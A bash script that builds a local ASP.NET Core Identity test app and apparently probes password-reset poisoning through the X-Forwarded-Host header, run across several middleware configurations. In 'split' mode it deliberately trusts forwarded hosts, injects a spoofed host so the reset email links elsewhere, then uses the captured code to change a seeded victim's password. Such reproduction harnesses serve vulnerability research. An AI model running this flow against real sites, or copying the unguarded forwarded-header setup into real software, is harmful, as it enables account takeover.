#!/usr/bin/env bash
# Inert synthetic probe. Loopback only, reserved .example hosts, no external targets.
set -uo pipefail

TAG="${1:?}"; SDK="${2:?}"; TFM="${3:?}"; PKG="${4:?}"
WORK="${RUNNER_TEMP:-/tmp}/v5e008r1/$TAG"
rm -rf "$WORK"
mkdir -p "$WORK"
cd "$WORK"

echo "V5E008 TAG=$TAG SDK=$SDK TFM=$TFM PKG=$PKG"
dotnet --version
dotnet --list-runtimes | grep -E 'Microsoft\.(AspNetCore|NETCore)\.App' || true

cat > global.json <<JSON
{ "sdk": { "version": "$SDK", "rollForward": "disable" } }
JSON

cat > probe.csproj <<XML
<Project Sdk="Microsoft.NET.Sdk.Web">
  <PropertyGroup>
    <TargetFramework>$TFM</TargetFramework>
    <Nullable>enable</Nullable>
    <ImplicitUsings>enable</ImplicitUsings>
  </PropertyGroup>
  <ItemGroup>
    <PackageReference Include="Microsoft.AspNetCore.Identity.UI" Version="$PKG" />
    <PackageReference Include="Microsoft.AspNetCore.Identity.EntityFrameworkCore" Version="$PKG" />
    <PackageReference Include="Microsoft.EntityFrameworkCore.Sqlite" Version="$PKG" />
  </ItemGroup>
</Project>
XML

cat > appsettings.json <<'JSON'
{
  "AllowedHosts": "allowed.example",
  "Logging": { "LogLevel": { "Default": "Warning", "Microsoft.AspNetCore": "Warning" } }
}
JSON

mkdir -p Pages/Shared
cat > Pages/Shared/_LoginPartial.cshtml <<'CSHTML'
@using Microsoft.AspNetCore.Identity
@inject SignInManager<IdentityUser> SignInManager
@inject UserManager<IdentityUser> UserManager

<ul class="navbar-nav">
@if (SignInManager.IsSignedIn(User))
{
    <li class="nav-item">
        <a class="nav-link text-dark text-break" asp-area="Identity" asp-page="/Account/Manage/Index" title="Manage">Hello @User.Identity?.Name!</a>
    </li>
    <li class="nav-item">
        <form class="form-inline" asp-area="Identity" asp-page="/Account/Logout" asp-route-returnUrl="@Url.Page("/Index", new { area = "" })">
            <button type="submit" class="nav-link btn btn-link text-dark">Logout</button>
        </form>
    </li>
}
else
{
    <li class="nav-item">
        <a class="nav-link text-dark" asp-area="Identity" asp-page="/Account/Register">Register</a>
    </li>
    <li class="nav-item">
        <a class="nav-link text-dark" asp-area="Identity" asp-page="/Account/Login">Login</a>
    </li>
}
</ul>
CSHTML

cat > Program.cs <<'CS'
using Microsoft.AspNetCore.Identity;
using Microsoft.AspNetCore.Identity.EntityFrameworkCore;
using Microsoft.AspNetCore.Identity.UI.Services;
using Microsoft.EntityFrameworkCore;
using Microsoft.AspNetCore.HttpOverrides;

var mode = Environment.GetEnvironmentVariable("PROBE_MODE") ?? "split";
var dbFile = Environment.GetEnvironmentVariable("PROBE_DB") ?? "probe.db";

var builder = WebApplication.CreateBuilder(args);
builder.Services.AddDbContext<AppDb>(o => o.UseSqlite("Data Source=" + dbFile));
builder.Services.AddDefaultIdentity<IdentityUser>(o => o.SignIn.RequireConfirmedAccount = true)
    .AddEntityFrameworkStores<AppDb>();
builder.Services.AddControllersWithViews();
builder.Services.AddRazorPages();
builder.Services.AddSingleton<IEmailSender, CaptureEmail>();

if (mode == "split" || mode == "repair" || mode == "order" || mode == "norouting")
{
    builder.Services.Configure<ForwardedHeadersOptions>(o =>
    {
        o.ForwardedHeaders = ForwardedHeaders.XForwardedHost;
        if (mode == "repair")
        {
            o.AllowedHosts.Add("allowed.example");
        }
    });
}

var app = builder.Build();

if (mode == "split" || mode == "repair" || mode == "order" || mode == "norouting")
{
    app.UseForwardedHeaders();
}
if (mode != "norouting")
{
    app.UseRouting();
}
if (mode == "order")
{
    app.UseHostFiltering();
}

app.MapGet("/host", (HttpContext c) => Results.Text(
    $"MODE={mode}|REQ_HOST={c.Request.Host.Value}|HEADER_HOST={c.Request.Headers.Host}|SCHEME={c.Request.Scheme}"));
app.MapGet("/admin", (HttpContext c) => Results.Text(
    $"ADMIN_MARKER|MODE={mode}|REQ_HOST={c.Request.Host.Value}")).RequireHost("admin.example");
app.MapGet("/last-email", () => Results.Text(CaptureEmail.Last ?? ""));
app.MapGet("/diag/password", async (UserManager<IdentityUser> um) =>
{
    var u = await um.FindByEmailAsync("victim@example.com");
    if (u is null) return Results.Text("NOUSER");
    var a = await um.CheckPasswordAsync(u, "InitialSynthetic1!");
    var b = await um.CheckPasswordAsync(u, "SecondSynthetic1!");
    return Results.Text($"INITIAL_OK={a}|NEW_OK={b}");
});
app.MapRazorPages();

using (var scope = app.Services.CreateScope())
{
    var db = scope.ServiceProvider.GetRequiredService<AppDb>();
    await db.Database.EnsureCreatedAsync();
    var um = scope.ServiceProvider.GetRequiredService<UserManager<IdentityUser>>();
    if (await um.FindByEmailAsync("victim@example.com") is null)
    {
        var u = new IdentityUser { UserName = "victim@example.com", Email = "victim@example.com", EmailConfirmed = true };
        var r = await um.CreateAsync(u, "InitialSynthetic1!");
        Console.WriteLine($"SEED_OK={r.Succeeded}");
        foreach (var e in r.Errors) Console.WriteLine($"SEED_ERR={e.Description}");
    }
}

Console.WriteLine($"PROBE_LISTENING mode={mode}");
app.Run();

public sealed class AppDb : IdentityDbContext<IdentityUser>
{
    public AppDb(DbContextOptions<AppDb> options) : base(options) { }
}

public sealed class CaptureEmail : IEmailSender
{
    public static string Last { get; set; } = "";
    public Task SendEmailAsync(string email, string subject, string htmlMessage)
    {
        Last = htmlMessage;
        return Task.CompletedTask;
    }
}
CS

if ! dotnet build -c Release --nologo -v:minimal > build.log 2>&1; then
  echo "V5E008 TAG=$TAG BUILD_FAILED"
  tail -60 build.log
  exit 1
fi
tail -5 build.log

TOKEN_OF() {
  python3 - "$1" <<'PY'
import re,sys
h=open(sys.argv[1],encoding='utf-8',errors='replace').read()
m=re.search(r'name="__RequestVerificationToken"[^>]*value="([^"]*)"', h)
if not m:
    m=re.search(r'value="([^"]*)"[^>]*name="__RequestVerificationToken"', h)
print(m.group(1) if m else '')
PY
}

INPUT_OF() {
  python3 - "$1" <<'PY'
import re,sys,html
h=open(sys.argv[1],encoding='utf-8',errors='replace').read()
m=re.search(r'name="Input\.Code"[^>]*value="([^"]*)"', h)
if not m:
    m=re.search(r'value="([^"]*)"[^>]*name="Input\.Code"', h)
print(html.unescape(m.group(1)) if m else '')
PY
}

LINK_OF() {
  python3 - "$1" <<'PY'
import re,sys,html
h=open(sys.argv[1],encoding='utf-8',errors='replace').read()
m=re.search(r"href='([^']+)'", h) or re.search(r'href="([^"]+)"', h)
print(html.unescape(m.group(1)) if m else '')
PY
}

HOST_OF() {
  python3 - "$1" <<'PY'
import sys,urllib.parse
u=urllib.parse.urlsplit(sys.argv[1])
print(u.hostname or "")
PY
}

wait_ready() {
  local port="$1" mode="$2"
  for _ in $(seq 1 90); do
    local code
    code=$(curl -sS -o /dev/null -w '%{http_code}' -H 'Host: allowed.example' "http://127.0.0.1:$port/host" || true)
    if [ "$code" = "200" ]; then
      echo "V5E008 TAG=$TAG MODE=$mode READY"
      return 0
    fi
    sleep 0.5
  done
  echo "V5E008 TAG=$TAG MODE=$mode NOT_READY"
  return 1
}

req() {
  local label="$1" path="$2" host="$3" xfh="$4" port="$5"
  local -a hdr=(-H "Host: $host")
  if [ -n "$xfh" ]; then hdr+=(-H "X-Forwarded-Host: $xfh"); fi
  local code body
  code=$(curl -sS -o body.tmp -w '%{http_code}' "${hdr[@]}" "http://127.0.0.1:$port$path" || true)
  body=$(tr '\n' ' ' < body.tmp | sed 's/  */ /g' | cut -c1-300)
  echo "V5E008 TAG=$TAG MODE=$MODE $label HTTP=$code BODY=$body"
}

identity_flow() {
  local label="$1" host="$2" xfh="$3" port="$4"
  local jar="jar-$label.txt"
  rm -f "$jar" page.html resp.html headers.txt email.html
  local -a hdr=(-H "Host: $host")
  if [ -n "$xfh" ]; then hdr+=(-H "X-Forwarded-Host: $xfh"); fi
  local code tok postcode loc link lhost
  code=$(curl -sS -o page.html -w '%{http_code}' -c "$jar" -b "$jar" "${hdr[@]}" "http://127.0.0.1:$port/Identity/Account/ForgotPassword" || true)
  tok=$(TOKEN_OF page.html)
  echo "V5E008 TAG=$TAG MODE=$MODE $label GET HTTP=$code TOKEN_LEN=${#tok}"
  postcode=$(curl -sS -o resp.html -D headers.txt -w '%{http_code}' -c "$jar" -b "$jar" "${hdr[@]}" \
    --data-urlencode "Input.Email=victim@example.com" \
    --data-urlencode "__RequestVerificationToken=$tok" \
    "http://127.0.0.1:$port/Identity/Account/ForgotPassword" || true)
  loc=$(grep -i '^location:' headers.txt | tr -d '\r' | head -1)
  echo "V5E008 TAG=$TAG MODE=$MODE $label POST HTTP=$postcode $loc"
  curl -sS -o email.html -H 'Host: allowed.example' "http://127.0.0.1:$port/last-email" >/dev/null 2>&1 || true
  echo "V5E008 TAG=$TAG MODE=$MODE $label EMAIL_LEN=$(wc -c < email.html 2>/dev/null || echo 0)"
  link=$(LINK_OF email.html)
  lhost=$(HOST_OF "$link")
  echo "V5E008 TAG=$TAG MODE=$MODE $label LINK=$link"
  echo "V5E008 TAG=$TAG MODE=$MODE $label LINK_HOST=$lhost"
  printf '%s' "$link" > "link-$label.txt"
}

run_mode() {
  local MODE="$1" PORT="$2"
  echo "===== V5E008 TAG=$TAG MODE=$MODE PORT=$PORT ====="
  rm -f "probe-$MODE.db" "probe-$MODE.db-shm" "probe-$MODE.db-wal"
  local -a envs=(PROBE_MODE="$MODE" PROBE_DB="probe-$MODE.db" ASPNETCORE_URLS="http://127.0.0.1:$PORT" DOTNET_ENVIRONMENT=Production)
  if [ "$MODE" = "auto" ]; then envs+=(ASPNETCORE_FORWARDEDHEADERS_ENABLED=true); fi
  env "${envs[@]}" dotnet run --no-build -c Release > "run-$MODE.log" 2>&1 &
  local pid=$!
  if ! wait_ready "$PORT" "$MODE"; then
    echo "V5E008 TAG=$TAG MODE=$MODE LOG_BEGIN"
    tail -80 "run-$MODE.log"
    echo "V5E008 TAG=$TAG MODE=$MODE LOG_END"
    kill "$pid" 2>/dev/null || true
    wait "$pid" 2>/dev/null || true
    return 1
  fi

  grep -E 'SEED_OK|SEED_ERR' "run-$MODE.log" 2>/dev/null | while read -r l; do echo "V5E008 TAG=$TAG MODE=$MODE APP $l"; done
  req USERSTATE /diag/password allowed.example "" "$PORT"
  req RAW_ALLOWED /host allowed.example "" "$PORT"
  req XFWD_ALT /host allowed.example alt.example "$PORT"
  req ROUTE_ADMIN_NO_XFH /admin allowed.example "" "$PORT"
  req ROUTE_ADMIN_XFH_ADMIN /admin allowed.example admin.example "$PORT"
  req NEG_RAW_ALT /host alt.example "" "$PORT"
  req LEGIT /host allowed.example "" "$PORT"

  if [ "$MODE" = "split" ]; then
    identity_flow ID_BENIGN allowed.example "" "$PORT"
    identity_flow ID_XFWD allowed.example alt.example "$PORT"
    local link code
    link=$(cat link-ID_XFWD.txt 2>/dev/null || true)
    if [ -n "$link" ]; then
      code=$(python3 - "$link" <<'PY'
import sys,urllib.parse
u=urllib.parse.urlsplit(sys.argv[1])
print(urllib.parse.parse_qs(u.query).get("code",[""])[0])
PY
)
      echo "V5E008 TAG=$TAG MODE=$MODE ID_XFWD CODE_LEN=${#code}"
      local rjar="jar-reset.txt" rhdr rcode rpage rtok rcodeval rpost rloc newpw="SecondSynthetic1!"
      rm -f "$rjar" reset.html rheaders.txt
      rpage=$(curl -sS -o reset.html -w '%{http_code}' -c "$rjar" -b "$rjar" -H 'Host: allowed.example' --get --data-urlencode "code=$code" "http://127.0.0.1:$PORT/Identity/Account/ResetPassword" || true)
      rtok=$(TOKEN_OF reset.html)
      rcodeval=$(INPUT_OF reset.html)
      echo "V5E008 TAG=$TAG MODE=$MODE RESET_GET HTTP=$rpage TOKEN_LEN=${#rtok} CODE_LEN=${#rcodeval}"
      rpost=$(curl -sS -o reset-resp.html -D rheaders.txt -w '%{http_code}' -c "$rjar" -b "$rjar" -H 'Host: allowed.example' \
        --data-urlencode "Input.Email=victim@example.com" \
        --data-urlencode "Input.Password=$newpw" \
        --data-urlencode "Input.ConfirmPassword=$newpw" \
        --data-urlencode "Input.Code=$rcodeval" \
        --data-urlencode "__RequestVerificationToken=$rtok" \
        "http://127.0.0.1:$PORT/Identity/Account/ResetPassword" || true)
      rloc=$(grep -i '^location:' rheaders.txt | tr -d '\r' | head -1)
      echo "V5E008 TAG=$TAG MODE=$MODE RESET_POST HTTP=$rpost $rloc"
      local diag
      diag=$(curl -sS -H 'Host: allowed.example' "http://127.0.0.1:$PORT/diag/password" || true)
      echo "V5E008 TAG=$TAG MODE=$MODE DIAG_PASSWORD $diag"
    fi
  elif [ "$MODE" = "repair" ]; then
    identity_flow ID_REPAIR allowed.example alt.example "$PORT"
  elif [ "$MODE" = "auto" ] || [ "$MODE" = "plain" ]; then
    identity_flow ID_${MODE^^} allowed.example alt.example "$PORT"
  fi

  if grep -qi "exception" "run-$MODE.log" 2>/dev/null; then
    echo "V5E008 TAG=$TAG MODE=$MODE APP_EXCEPTION"
    grep -i -A 4 "exception" "run-$MODE.log" | head -40
  fi
  kill "$pid" 2>/dev/null || true
  wait "$pid" 2>/dev/null || true
}

run_mode split 56011 || true
run_mode repair 56012 || true
run_mode order 56013 || true
run_mode norouting 56014 || true
run_mode auto 56015 || true
run_mode plain 56016 || true
echo "V5E008 TAG=$TAG DONE"
